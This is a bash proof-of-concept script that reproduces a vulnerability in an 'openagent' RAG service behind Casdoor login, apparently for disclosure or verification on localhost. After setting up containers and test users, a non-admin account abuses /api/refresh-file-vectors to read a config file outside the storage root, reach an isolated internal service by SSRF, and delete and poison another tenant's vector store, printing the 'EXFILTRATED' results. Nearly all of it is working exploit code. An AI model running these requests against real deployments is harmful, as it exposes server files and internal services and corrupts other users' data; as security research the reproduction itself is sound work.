#!/usr/bin/env bash
# Real-Casdoor reproduction of OA-RAG-01 (store-admin LFR/SSRF via refresh-file-vectors).
# Requires: docker, go, python3, curl, jq. Localhost only.
set -euo pipefail

CASDOOR_URL="${CASDOOR_URL:-http://127.0.0.1:18000}"
OA_URL="${OA_URL:-http://127.0.0.1:14000}"
MOCK_PORT="${MOCK_PORT:-19001}"
SSRF_NET="${SSRF_NET:-oa-ssrf-net}"
SSRF_IP="${SSRF_IP:-172.30.0.10}"
SSRF_PORT="${SSRF_PORT:-19002}"
SSRF_CONTAINER="${SSRF_CONTAINER:-oa-ssrf-target}"
WORK="${WORK:-/tmp/opencode/oa-casdoor-repro}"
CASDOOR_DIR="${CASDOOR_DIR:-/tmp/opencode/casdoor}"
OA_SRC="${OA_SRC:-$HOME/Repos/openagent}"
OA_BIN="${OA_BIN:-}"
APP="app-built-in"; ORG="built-in"
TUSER="teacher1"; TPASS="Teacher123!"
VUSER="victim1"; VPASS="Victim123!"
ADMIN_PASS="casdoor123"
EXPECT_DELETE="${EXPECT_DELETE:-1}"
CONFIG_MARKER="OA_CONTROLLED_CONFIG_MARKER_9f4c2a"
VICTIM_MARKER="VICTIM_ORIGINAL_MARKER_4d1e8b"
POISON_MARKER="POISONED_BY_TEACHER_7c3a91"
SSRF_MARKER="ssrf-internal-marker-SSRF_INTERNAL_456"

mkdir -p "$WORK" "$CASDOOR_DIR/data"

say() { printf '\n[%s] %s\n' "$(date -u +%H:%M:%SZ)" "$*"; }
ok()  { printf '  PASS: %s\n' "$*"; }
bad() { printf '  FAIL: %s\n' "$*"; exit 1; }

retry_curl() {
  local out i
  for i in $(seq 1 20); do
    out="$(curl -s "$@")" || true
    if ! printf '%s' "$out" | grep -q 'SQLITE_BUSY'; then
      printf '%s' "$out"
      return 0
    fi
    sleep 1
  done
  printf '%s' "$out"
  return 1
}

stop_pidfile() { # pidfile pattern
  local p
  if [ -f "$1" ]; then
    p="$(cat "$1" 2>/dev/null || true)"
    if [ -n "$p" ] && ps -p "$p" -o args= 2>/dev/null | grep -q "$2"; then
      kill "$p" 2>/dev/null || true
      sleep 1
    fi
    rm -f "$1"
  fi
}

# --- 1. Casdoor container -----------------------------------------------------
if ! curl -fsS --max-time 2 "$CASDOOR_URL/api/health" >/dev/null 2>&1; then
  say "starting Casdoor container"
  cat > "$CASDOOR_DIR/app.conf" <<'CONF'
appname = casdoor
httpport = 8000
runmode = dev
copyrequestbody = true
driverName = sqlite3
dataSourceName = /data/casdoor.db
dbName = casdoor
tableNamePrefix =
showSql = false
redisEndpoint =
defaultStorageProvider =
isCloudIntranet = false
authState = "casdoor"
socks5Proxy =
verificationCodeTimeout = 10
initScore = 0
logPostOnly = true
isUsernameLowered = false
origin =
originFrontend =
staticBaseUrl = "https://cdn.casbin.org"
isDemoMode = false
batchSize = 100
showGithubCorner = false
forceLanguage = ""
defaultLanguage = "en"
defaultApplication = "app-built-in"
maxItemsForFlatMenu = 7
enableErrorMask = false
enableGzip = true
inactiveTimeoutMinutes =
ldapServerPort = 389
ldapsCertId = ""
ldapsServerPort = 636
radiusServerPort = 1812
radiusDefaultOrganization = "built-in"
radiusSecret = "secret"
quota = {"organization": -1, "user": -1, "application": -1, "provider": -1}
logConfig = {"adapter":"file", "filename": "logs/casdoor.log", "maxdays":99999, "perm":"0770"}
initDataNewOnly = false
initDataFile = "./init_data.json"
frontendBaseDir = "../cc_0"
CONF
  docker rm -f oa-casdoor >/dev/null 2>&1 || true
  docker run -d --name oa-casdoor --user 0 -p 18000:8000 \
    -v "$CASDOOR_DIR/app.conf:/conf/app.conf" -v "$CASDOOR_DIR/data:/data" \
    casbin/casdoor:latest >/dev/null
  for i in $(seq 1 60); do
    curl -fsS --max-time 2 "$CASDOOR_URL/api/health" >/dev/null 2>&1 && break
    sleep 1
  done
fi
curl -fsS --max-time 3 "$CASDOOR_URL/api/health" >/dev/null || bad "Casdoor not reachable at $CASDOOR_URL"
ok "Casdoor reachable"

# --- 2. Admin login + org privilege consent ---------------------------------
curl -s --max-time 5 -X POST "$CASDOOR_URL/api/init-admin-password" -d "password=$ADMIN_PASS" >/dev/null || true
CK="$WORK/casdoor_admin.cookies"
retry_curl --max-time 8 -c "$CK" -X POST "$CASDOOR_URL/api/login" \
  -H 'Content-Type: application/json' \
  -d "{\"application\":\"$APP\",\"organization\":\"$ORG\",\"username\":\"admin\",\"password\":\"$ADMIN_PASS\",\"type\":\"login\"}" \
  | jq -e '.status=="ok"' >/dev/null || bad "Casdoor admin login failed"
ok "Casdoor admin login"

ORG_JSON="$(retry_curl -b "$CK" "$CASDOOR_URL/api/get-organization?id=admin/$ORG")"
echo "$ORG_JSON" | jq '.data | .hasPrivilegeConsent=true' > "$WORK/org_update.json"
retry_curl -b "$CK" -X POST "$CASDOOR_URL/api/update-organization?id=admin/$ORG" \
  -H 'Content-Type: application/json' --data-binary @"$WORK/org_update.json" >/dev/null
ok "org hasPrivilegeConsent=true"

# --- 3. App + cert + user ----------------------------------------------------
APP_JSON="$(retry_curl -b "$CK" "$CASDOOR_URL/api/get-application?id=admin/$APP")"
CID="$(echo "$APP_JSON" | jq -r '.data.clientId')"
CSEC="$(echo "$APP_JSON" | jq -r '.data.clientSecret')"
[ -n "$CID" ] && [ "$CID" != "null" ] || bad "could not read clientId"
ok "app credentials read (clientId=$CID)"

CERT_JSON="$(retry_curl -b "$CK" "$CASDOOR_URL/api/get-cert?id=admin/cert-built-in")"
echo "$CERT_JSON" | jq '.data | {owner:"built-in",name:"cert-openagent",displayName:"OpenAgent Cert",scope:.scope,type:.type,cryptoAlgorithm:.cryptoAlgorithm,bitSize:.bitSize,expireInYears:.expireInYears,certificate:.certificate,privateKey:.privateKey}' > "$WORK/cert_add.json"
retry_curl -b "$CK" -X POST "$CASDOOR_URL/api/add-cert" -H 'Content-Type: application/json' --data-binary @"$WORK/cert_add.json" >/dev/null || true
ok "cert-openagent present in built-in org"

# update app: cert owned by built-in org (openagent SDK GetCert uses organizationName as owner)
echo "$APP_JSON" | jq --arg ru "$OA_URL/api/signin" --arg ru2 "$OA_URL" \
  '.data | .cert="cert-openagent" | .redirectUris=[$ru,$ru2] | .grantTypes=["authorization_code","refresh_token"] | .enableSigninSession=true' > "$WORK/app_update.json"
retry_curl -b "$CK" -X POST "$CASDOOR_URL/api/update-application?id=admin/$APP" \
  -H 'Content-Type: application/json' --data-binary @"$WORK/app_update.json" >/dev/null
ok "app updated (redirectUris, grantTypes, cert-openagent)"

retry_curl -b "$CK" -X POST "$CASDOOR_URL/api/add-user" -H 'Content-Type: application/json' \
  -d "{\"owner\":\"$ORG\",\"name\":\"$TUSER\",\"displayName\":\"Teacher One\",\"type\":\"chat-admin\",\"password\":\"$TPASS\",\"passwordType\":\"plain\",\"email\":\"$TUSER@example.com\",\"emailVerified\":true,\"signupApplication\":\"$APP\",\"isAdmin\":false}" >/dev/null || true
ok "user $ORG/$TUSER ready (type chat-admin, isAdmin=false)"
retry_curl -b "$CK" -X POST "$CASDOOR_URL/api/add-user" -H 'Content-Type: application/json' \
  -d "{\"owner\":\"$ORG\",\"name\":\"$VUSER\",\"displayName\":\"Victim Tenant\",\"type\":\"chat-admin\",\"password\":\"$VPASS\",\"passwordType\":\"plain\",\"email\":\"$VUSER@example.com\",\"emailVerified\":true,\"signupApplication\":\"$APP\",\"isAdmin\":false}" >/dev/null || true
ok "user $ORG/$VUSER ready (independent tenant, type chat-admin, isAdmin=false)"

# --- 4. Controlled deployment config marker + build/start openagent ----------
mkdir -p "$WORK/controlled-deployment"
cat > "$WORK/controlled-deployment/app.conf" <<CONF
httpport = 14000
appname = openagent
controlled_deployment_marker = $CONFIG_MARKER
mysql_dsn = root:NOT_A_REAL_DB_PASSWORD@tcp(127.0.0.1:3306)/openagent
CONF
if [ -n "$OA_BIN" ]; then
  say "using pre-built openagent binary: $OA_BIN"
  cp "$OA_BIN" "$WORK/openagent"
  chmod +x "$WORK/openagent"
else
  say "building openagent"
  (cd "$OA_SRC" && go build -o "$WORK/openagent" .) >/dev/null
fi
say "starting openagent on $OA_URL"
stop_pidfile "$WORK/openagent.pid" openagent
rm -f "$WORK/oa.db"
( cd "$WORK"; exec env driverName=sqlite3 dataSourceName="$WORK/oa.db" dbName=openagent \
  issuer="$CASDOOR_URL" clientId="$CID" clientSecret="$CSEC" \
  casdoorOrganization="$ORG" casdoorApplication="$APP" \
  nohup ./openagent > "$WORK/openagent.log" 2>&1 < /dev/null ) &
echo $! > "$WORK/openagent.pid"
for i in $(seq 1 30); do
  curl -fsS --max-time 2 "$OA_URL/api/health" >/dev/null 2>&1 && break
  sleep 1
done
curl -fsS --max-time 3 "$OA_URL/api/health" >/dev/null || bad "openagent not reachable"
ok "openagent running with Casdoor issuer"

# --- 5. Mock embeddings + SSRF target ---------------------------------------
cat > "$WORK/mock.py" <<PY
import json
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_POST(self):
        n=int(self.headers.get('Content-Length') or 0); self.rfile.read(n)
        body=json.dumps({"object":"list","data":[{"object":"embedding","index":0,"embedding":[0.1,0.2,0.3,0.4]}],"model":"mock","usage":{"prompt_tokens":3,"total_tokens":3}}).encode()
        self.send_response(200); self.send_header('Content-Type','application/json'); self.send_header('Content-Length',str(len(body))); self.end_headers(); self.wfile.write(body)
    def do_GET(self):
        body=b'{"internal":"ssrf-marker-SSRF_OK_123"}'
        self.send_response(200); self.send_header('Content-Type','text/plain'); self.send_header('Content-Length',str(len(body))); self.end_headers(); self.wfile.write(body)
    def log_message(self,*a): pass
HTTPServer(('127.0.0.1',$MOCK_PORT),H).serve_forever()
PY
stop_pidfile "$WORK/mock.pid" mock.py
( nohup python3 "$WORK/mock.py" > "$WORK/mock.log" 2>&1 < /dev/null & echo $! > "$WORK/mock.pid" )
for i in $(seq 1 20); do curl -fsS --max-time 1 "http://127.0.0.1:$MOCK_PORT/health" >/dev/null 2>&1 && break; sleep 0.5; done
ok "mock embedding server on 127.0.0.1:$MOCK_PORT"

# Separate isolated internal service on its own Docker bridge network and IP.
cat > "$WORK/ssrf_target.py" <<'PY'
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        body=('{"internal":"ssrf-internal-marker-SSRF_INTERNAL_456"}').encode()
        self.send_response(200); self.send_header('Content-Type','text/plain'); self.send_header('Content-Length',str(len(body))); self.end_headers(); self.wfile.write(body)
    def log_message(self,*a): pass
HTTPServer(('0.0.0.0',int(sys.argv[1])),H).serve_forever()
PY
docker network inspect "$SSRF_NET" >/dev/null 2>&1 || docker network create --subnet=172.30.0.0/24 "$SSRF_NET" >/dev/null
docker rm -f "$SSRF_CONTAINER" >/dev/null 2>&1 || true
docker run -d --name "$SSRF_CONTAINER" --network "$SSRF_NET" --ip "$SSRF_IP" \
  -v "$WORK/ssrf_target.py:/ssrf_target.py:ro" python:3.12-slim python3 /ssrf_target.py "$SSRF_PORT" >/dev/null
for i in $(seq 1 30); do curl -fsS --max-time 1 "http://$SSRF_IP:$SSRF_PORT/health" >/dev/null 2>&1 && break; sleep 1; done
curl -fsS --max-time 2 "http://$SSRF_IP:$SSRF_PORT/health" >/dev/null || bad "isolated SSRF target not reachable at $SSRF_IP:$SSRF_PORT"
ok "isolated SSRF target on separate private address $SSRF_IP:$SSRF_PORT"

# --- 6. Admin (Casdoor) session -> register providers ------------------------
code_login() { # user pass state
  retry_curl --max-time 8 -X POST "$CASDOOR_URL/api/login?clientId=$CID&redirectUri=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=""))' "$OA_URL/api/signin")&scope=openid%20profile%20email&state=$3" \
    -H 'Content-Type: application/json' \
    -d "{\"application\":\"$APP\",\"organization\":\"$ORG\",\"username\":\"$1\",\"password\":\"$2\",\"type\":\"code\"}" | jq -r '.data'
}
casdoor_oa_signin() { # user pass state cookieFile outFile
  local attempt code
  for attempt in $(seq 1 8); do
    code="$(code_login "$1" "$2" "$3" || true)"
    if [ -z "$code" ] || [ "$code" = "null" ]; then sleep 1; continue; fi
    curl -s --max-time 10 -c "$4" -X POST "$OA_URL/api/signin?code=$code&state=$3" > "$5" || true
    if jq -e '.status=="ok"' "$5" >/dev/null 2>&1; then return 0; fi
    sleep 1
  done
  return 1
}
casdoor_oa_signin admin "$ADMIN_PASS" admstate "$WORK/oa_admin.cookies" "$WORK/admin_signin.json" \
  || bad "openagent admin signin failed"
ok "openagent admin session via Casdoor"

for body in \
  "{\"owner\":\"admin\",\"name\":\"e2e-emb\",\"category\":\"Embedding\",\"type\":\"Local\",\"subType\":\"custom-embedding\",\"compatibleProvider\":\"text-embedding-ada-002\",\"clientSecret\":\"sk\",\"providerUrl\":\"http://127.0.0.1:$MOCK_PORT\",\"isDefault\":true,\"state\":\"Active\"}" \
  "{\"owner\":\"admin\",\"name\":\"e2e-model\",\"category\":\"Model\",\"type\":\"Local\",\"subType\":\"custom-model\",\"clientSecret\":\"sk\",\"providerUrl\":\"http://127.0.0.1:$MOCK_PORT\",\"isDefault\":true,\"state\":\"Active\"}"; do
  curl -s -b "$WORK/oa_admin.cookies" -X POST "$OA_URL/api/add-provider" -H 'Content-Type: application/json' -d "$body" | jq -e '.status=="ok"' >/dev/null
done
ok "embedding/model providers registered"

# --- 7. Real Casdoor store-admin teacher1 ------------------------------------
casdoor_oa_signin "$TUSER" "$TPASS" realrepro1 "$WORK/oa_teacher.cookies" "$WORK/teacher_signin.json" \
  || bad "teacher1 signin failed"
jq -e '.status=="ok" and .data.type=="chat-admin" and .data.isAdmin==false' "$WORK/teacher_signin.json" >/dev/null \
  || bad "teacher1 signin did not yield chat-admin/isAdmin=false"
ok "teacher1 Casdoor signin -> type=chat-admin, isAdmin=false"

curl -s -b "$WORK/oa_teacher.cookies" "$OA_URL/api/get-global-sites" > "$WORK/global_sites.json"
jq -e '.status=="error"' "$WORK/global_sites.json" >/dev/null || bad "teacher1 unexpectedly passed global-admin check"
ok "teacher1 denied on global-only /api/get-global-sites"

curl -s -b "$WORK/oa_teacher.cookies" -X POST "$OA_URL/api/refresh-file-vectors" -H 'Content-Type: application/json' \
  -d "{\"owner\":\"admin\",\"store\":\"store-built-in\",\"name\":\"teacher-config.md\",\"url\":\"$WORK/controlled-deployment/app.conf\"}" | jq -e '.status=="ok"' >/dev/null
sleep 1
curl -s -b "$WORK/oa_teacher.cookies" "$OA_URL/api/get-global-vectors" > "$WORK/vectors_local.json"
python3 - "$WORK/vectors_local.json" "$CONFIG_MARKER" <<'PY'
import json,sys
v=json.load(open(sys.argv[1])).get("data") or []
hit=[x for x in v if "teacher-config" in str(x.get("file")) and sys.argv[2] in (x.get("text") or "")]
assert hit, "controlled-deployment config marker not in vectors"
print("  EXFILTRATED:", repr(hit[0]["text"][:160]))
PY
ok "teacher1 read pre-existing controlled-deployment config marker outside storage root"

curl -s -b "$WORK/oa_teacher.cookies" -X POST "$OA_URL/api/refresh-file-vectors" -H 'Content-Type: application/json' \
  -d "{\"owner\":\"admin\",\"store\":\"store-built-in\",\"name\":\"teacher-ssrf.md\",\"url\":\"http://$SSRF_IP:$SSRF_PORT/internal-secret\"}" | jq -e '.status=="ok"' >/dev/null
sleep 1
curl -s -b "$WORK/oa_teacher.cookies" "$OA_URL/api/get-global-vectors" > "$WORK/vectors_ssrf.json"
python3 - "$WORK/vectors_ssrf.json" "$SSRF_MARKER" <<'PY'
import json,sys
v=json.load(open(sys.argv[1])).get("data") or []
hit=[x for x in v if "teacher-ssrf" in str(x.get("file")) and sys.argv[2] in (x.get("text") or "")]
assert hit, "isolated internal SSRF marker not in vectors"
print("  EXFILTRATED:", repr(hit[0]["text"][:160]))
PY
ok "teacher1 SSRF to isolated internal service $SSRF_IP:$SSRF_PORT exfiltrated"

# --- 8. Cross-tenant vector deletion + poisoning (real Casdoor) --------------
victim_login() {
  casdoor_oa_signin "$VUSER" "$VPASS" victimstate1 "$WORK/oa_victim.cookies" "$WORK/victim_signin.json" \
    || bad "victim1 signin failed"
  jq -e '.status=="ok" and .data.type=="chat-admin" and .data.isAdmin==false' "$WORK/victim_signin.json" >/dev/null \
    || bad "victim1 signin did not yield chat-admin/isAdmin=false"
}
victim_login
ok "victim1 Casdoor signin -> independent tenant (type=chat-admin, isAdmin=false)"

curl -s -b "$WORK/oa_victim.cookies" -X POST "$OA_URL/api/add-store" -H 'Content-Type: application/json' \
  -d "{\"owner\":\"$VUSER\",\"name\":\"tenant-victim-store\"}" | jq -e '.status=="ok"' >/dev/null \
  || bad "victim1 could not create own store"
echo "$VICTIM_MARKER" > "$WORK/victim_original.txt"
curl -s -b "$WORK/oa_victim.cookies" -X POST "$OA_URL/api/refresh-file-vectors" -H 'Content-Type: application/json' \
  -d "{\"owner\":\"$VUSER\",\"store\":\"tenant-victim-store\",\"name\":\"victim-doc.md\",\"url\":\"$WORK/victim_original.txt\"}" | jq -e '.status=="ok"' >/dev/null \
  || bad "victim1 could not create initial vector in own store"
sleep 1
curl -s -b "$WORK/oa_victim.cookies" "$OA_URL/api/get-vectors?store=tenant-victim-store&pageSize=100&p=1" > "$WORK/vectors_victim_before.json"
python3 - "$WORK/vectors_victim_before.json" "$VICTIM_MARKER" <<'PY'
import json,sys
d=json.load(open(sys.argv[1])); v=d.get("data") or []
hit=[x for x in v if x.get("store")=="tenant-victim-store" and x.get("file")=="victim-doc.md" and sys.argv[2] in (x.get("text") or "")]
assert hit, "victim original vector not readable by victim"
print("  VICTIM BEFORE:", repr(hit[0]["text"][:80]))
PY
ok "victim1 own-store vector readable before attack"

echo "$POISON_MARKER" > "$WORK/poison.txt"
curl -s -b "$WORK/oa_teacher.cookies" -X POST "$OA_URL/api/refresh-file-vectors" -H 'Content-Type: application/json' \
  -d "{\"owner\":\"$VUSER\",\"store\":\"tenant-victim-store\",\"name\":\"victim-doc.md\",\"url\":\"$WORK/poison.txt\"}" | jq -e '.status=="ok"' >/dev/null \
  || bad "teacher1 cross-tenant refresh failed"
sleep 1
curl -s -b "$WORK/oa_victim.cookies" "$OA_URL/api/get-vectors?store=tenant-victim-store&pageSize=100&p=1" > "$WORK/vectors_victim_after.json"
python3 - "$WORK/vectors_victim_after.json" "$VICTIM_MARKER" "$POISON_MARKER" "$EXPECT_DELETE" <<'PY'
import json,sys
d=json.load(open(sys.argv[1])); v=d.get("data") or []
rows=[x for x in v if x.get("store")=="tenant-victim-store" and x.get("file")=="victim-doc.md"]
assert rows, "victim vector row missing after attack"
original_present = any(sys.argv[2] in (x.get("text") or "") for x in rows)
assert any(sys.argv[3] in (x.get("text") or "") for x in rows), "poison marker not present"
if sys.argv[4] == "1":
    assert not original_present, "victim original marker still present (set EXPECT_DELETE=0 for builds where owner-scoped delete skips admin-owned vectors)"
print("  VICTIM AFTER:", repr(rows[0]["text"][:80]))
print("  ORIGINAL_DELETED:", not original_present)
PY
if [ "$EXPECT_DELETE" = "1" ]; then
  ok "teacher1 deleted victim1 original vector and poisoned victim1 store"
else
  ok "teacher1 poisoned victim1 store (deletion not required on this build: EXPECT_DELETE=0)"
fi

# Also record cross-store read via the unprotected global-vector endpoint.
curl -s -b "$WORK/oa_teacher.cookies" "$OA_URL/api/get-global-vectors" > "$WORK/vectors_after_poison.json"
python3 - "$WORK/vectors_after_poison.json" "$POISON_MARKER" <<'PY'
import json,sys
v=json.load(open(sys.argv[1])).get("data") or []
assert any(x.get("store")=="tenant-victim-store" and x.get("file")=="victim-doc.md" and sys.argv[2] in (x.get("text") or "") for x in v), "poison not visible through get-global-vectors"
PY
ok "teacher1 reads poisoned victim-store vector via /api/get-global-vectors"

echo
echo "[+] ALL REAL-CASDOOR CHECKS PASSED — artifacts in $WORK"
